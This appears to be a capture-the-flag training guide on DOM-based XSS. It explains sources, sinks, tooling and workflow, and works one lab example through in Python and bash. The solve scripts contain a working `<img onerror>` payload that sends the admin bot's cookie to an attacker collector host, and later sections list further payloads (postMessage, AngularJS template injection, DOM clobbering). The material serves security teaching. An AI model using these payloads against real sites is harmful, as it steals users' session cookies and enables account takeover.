# DOM-Based XSS

> **Category:** Web · Client-side · **Difficulty:** Intermediate · **Lab demo:** `solves/s13_dom_xss.py` (verified ✔, real admin bot)
> **Prerequisites:** [10 XSS core](../../challenge-types/cross-site-scripting/README.md) · [04 JavaScript analysis](../../challenge-types/javascript-analysis/README.md)
> **Practice first:** exercise W13 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The page's own JavaScript reads attacker-controllable data (a **source**) and writes it into a dangerous API (a **sink**). The server may never see the payload.
- **Objective:** Find a source→sink flow and craft input that executes when the bot opens your URL.
- **Concepts:** Sources and sinks, `innerHTML` parsing rules, URL fragments, client-side routing.
- **Why organisers use it:** It requires reading JS rather than server responses, so scanners and view-source checks miss it.
- **Difficulty:** Intermediate.

## Recognition
- **Signals:** Your input appears on the page but **not in view-source** (only in DevTools Elements); pages that use `location.hash`/`location.search` to personalise content; single-page apps with client routing; JS containing `innerHTML`, `document.write`, `eval`, `setTimeout(string)`, `$(…).html()`, `location =`.
- **Descriptions:** "Personalised welcome page", "Our app runs entirely in your browser", "The server never sees your data".
- **Different from [12](../../challenge-types/reflected-xss/README.md):** reflected = the server echoes; DOM = client JS inserts.

## Prerequisites
- **Sources (attacker-controlled):** `location.hash`, `location.search`, `location.href`, `document.referrer`, `window.name`, `postMessage` data, `localStorage` (if attacker can set it), cookies.
- **Sinks:**

| Sink | Executes | Payload note |
|---|---|---|
| `innerHTML`, `outerHTML`, `insertAdjacentHTML` | HTML; **`<script>` does NOT run** | use `<img src=x onerror=…>`, `<svg onload=…>` |
| `document.write()` | HTML; `<script>` **does** run | any |
| `eval()`, `setTimeout("str")`, `new Function()` | JavaScript directly | `alert(1)` |
| `location`, `a.href`, `iframe.src` | `javascript:` URLs | `javascript:alert(1)` |
| jQuery `$(input)`, `.html()`, `.append()` | HTML | `<img src=x onerror=…>` |
| `element.setAttribute('on…', x)` / `src` | JS / URLs | depends |

- **Fragment (`#…`)**: never sent to the server, so server-side filters and logs never see it.
- **Encoding:** browsers URL-encode some characters in `location.href`/`hash`. Check whether the code calls `decodeURIComponent`.

## Tools
| Tool | Use | How |
|---|---|---|
| DevTools Sources | Search for sinks (`innerHTML`, `eval`, `document.write`), set breakpoints | Ctrl+Shift+F |
| DevTools Elements | See what the JS inserted | inspect after load |
| Burp **DOM Invader** (built-in browser) | Auto-traces sources to sinks with a canary | Burp browser → extension icon |
| `source_mapper.py` | List JS files to review | `python3 source_mapper.py http://t/` |

### Scripts and automation
- **Sink grep across all site JS:**
  ```bash
  grep -nE "innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|setTimeout\(|new Function|\.html\(|location(\.href)?\s*=" *.js
  ```
- **Burp DOM Invader:** enable it in Burp's browser, set the canary and browse. It reports source→sink flows automatically.

## Solving workflow
1. **Read the JS** (inline and external) and list sinks. Search for `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout`, `location=`, `.html(`.
2. **Trace each sink backwards** to its source. Is any part of the inserted value derived from `location`, `referrer`, `postMessage` or `window.name`?
3. **Check transformations on the way:** decoding (`decodeURIComponent`), filtering (`replace(/</g,…)`), and slicing.
4. **Plant a canary** in the source (`#zq1<b>x`) and look at the DOM to confirm the flow and whether HTML is parsed.
5. **Pick a sink-appropriate payload** (table in C). For `innerHTML`, use an event handler, not `<script>`.
6. **Build the URL,** test in your browser, add exfiltration, and send it to the bot.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Personalised greetings with zero server involvement: your name never touches our servers!"* Target: `http://localhost:5000/dom/welcome#YourName`.

**Vulnerable page:**
<!-- BEGIN lab-source routes/client.py:dom -->
_Vulnerable code: `challenges/web/scripts/lab/routes/client.py`_

```python
@bp.get("/dom/welcome")
def dom():
    return """<html><body><h1 id="hi"></h1>
<script>
  // Reads the fragment (#...) which never reaches the server.
  var name = decodeURIComponent(location.hash.slice(1)) || "guest";
  document.getElementById("hi").innerHTML = "Welcome, " + name;
</script></body></html>"""
```
<!-- END lab-source routes/client.py:dom -->

**Solve script:**
<!-- BEGIN demo-code s13 -->
_File: `challenges/web/scripts/lab/solves/s13_dom_xss.py`_

```python
"""13 DOM-based XSS: the sink is innerHTML, the source is location.hash."""
from urllib.parse import quote
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
page = requests.get(f"{BASE}/dom/welcome").text
step("Server response never contains our input. Read the JavaScript instead")
show("script", page[page.find("<script>"):page.find("</script>")], 400)
step("source = location.hash ; sink = innerHTML  -> <script> won't run via innerHTML, <img onerror> will")

payload = f"<img src=x onerror=\"fetch('{ATTACKER}/collect?c='+encodeURIComponent(document.cookie))\">"
victim_url = f"{BASE}/dom/welcome#{quote(payload)}"
show("victim url", victim_url)
show("bot", admin_bot("13", victim_url))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
```
<!-- END demo-code s13 -->

**Actual output:**
<!-- BEGIN demo-output s13 -->
```text
$ python3 solves/s13_dom_xss.py
[*] Server response never contains our input. Read the JavaScript instead
    script: <script>
  // Reads the fragment (#...) which never reaches the server.
  var name = decodeURIComponent(location.hash.slice(1)) || "guest";
  document.getElementById("hi").innerHTML = "Welcome, " + name;
[*] source = location.hash ; sink = innerHTML  -> <script> won't run via innerHTML, <img onerror> will
    victim url: http://localhost:5000/dom/welcome#%3Cimg%20src%3Dx%20onerror%3D%22fetch%28%27http%3A//localhost%3A5001/collect%3Fc%3D%27%2BencodeURIComponent%28document.cookie%29%29%22%3E
    bot: {'bot': 'visited'}
    exfil: {'args': {'c': 'admin_token=FLAG{hash_never_reaches_the_server}'}, 'body': '', 'path': '/collect?c=admin_token%3DFLAG%7Bhash_never_reaches_the_server%7D'}
[+] FLAG: FLAG{hash_never_reaches_the_server}
```
<!-- END demo-output s13 -->

**Interpretation:** The server response is static. The JS takes `location.hash` (source), URL-decodes it, and assigns it to `innerHTML` (sink). `<script>` would be inserted but not executed (an HTML5 rule for `innerHTML`), so the payload uses `<img src=x onerror=…>`, which fires when the broken image fails to load. The bot visited the `#…` URL and its cookie arrived.

**Why it works:** The "never touches our servers" claim is true, and irrelevant. The vulnerability is in the client code, which treats URL data as HTML. Using `textContent` instead of `innerHTML` fixes it.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s13 -->
_File: `challenges/web/scripts/lab/solves/s13_dom_xss.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 13 DOM XSS from a Kali terminal: grep the page's JS for the source->sink, put the payload in the #fragment.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
curl -s -X POST $A/reset >/dev/null
curl -s $T/dom/welcome | grep -oE '.{0,40}(location\.hash|innerHTML).{0,40}'
payload="<img src=x onerror=\"fetch('$A/collect?c='+encodeURIComponent(document.cookie))\">"
curl -s -G $T/bot/visit --data-urlencode demo=13 --data-urlencode "url=$T/dom/welcome#$(jq -rn --arg p "$payload" '$p|@uri')" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w13
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w13 | head -1)"
```
<!-- END demo-kali s13 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s13 -->
```text
$ bash solves/s13_dom_xss.sh
var name = decodeURIComponent(location.hash.slice(1)) || "guest";
  document.getElementById("hi").innerHTML = "Welcome, " + name;
{"bot":"visited"}
{"c":"admin_token=FLAG{hash_never_reaches_the_server}"}
[+] FLAG: FLAG{hash_never_reaches_the_server}
```
<!-- END demo-kali-output s13 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Using `<script>` with `innerHTML`:** it never runs. Use event handlers.
- **Hash not decoded:** if the code doesn't `decodeURIComponent`, your `%3C` stays literal. Use raw characters in the fragment (browsers keep most of them).
- **Code runs only on `hashchange`:** the bot loads the URL once, so make sure the sink runs on initial load (or use an iframe/`window.open` trick from your page).
- **Looking in view-source:** DOM XSS is invisible there; use Elements.
- **Dead end:** all sinks use `textContent`/`setAttribute('value')`, and no user-controlled data reaches HTML sinks.

### Advanced techniques and variations
- **`postMessage` handlers** without origin checks: `window.addEventListener('message', e => el.innerHTML = e.data)` → from your page: `w = open(target); w.postMessage('<img src=x onerror=…>','*')`.
- **jQuery selector sinks:** `$(location.hash)` in old jQuery parses HTML.
- **Client-side template injection:** AngularJS `{{constructor.constructor('alert(1)')()}}` when user input lands inside an `ng-app`.
- **DOM clobbering:** inject `<a id=config href=…>` so `window.config` becomes your element.
- **Prototype pollution → DOM XSS** via gadget properties in client libraries ([31](../../challenge-types/prototype-pollution/README.md)).

## Quick reference
| | |
|---|---|
| **Recognise** | input on page but not in view-source; JS uses `location.*` |
| **First 3 actions** | grep JS for sinks · trace to source · canary `#zq1<b>x` and inspect DOM |
| **Tools** | DevTools Sources/Elements, Burp DOM Invader |
| **Key payloads** | innerHTML: `#<img src=x onerror=…>` · eval: `#alert(1)` · location: `javascript:…` |
| **Next steps** | postMessage → open target from your page · Angular → CSTI |
| **Pitfalls** | `<script>` via innerHTML, encoding, hashchange-only code |
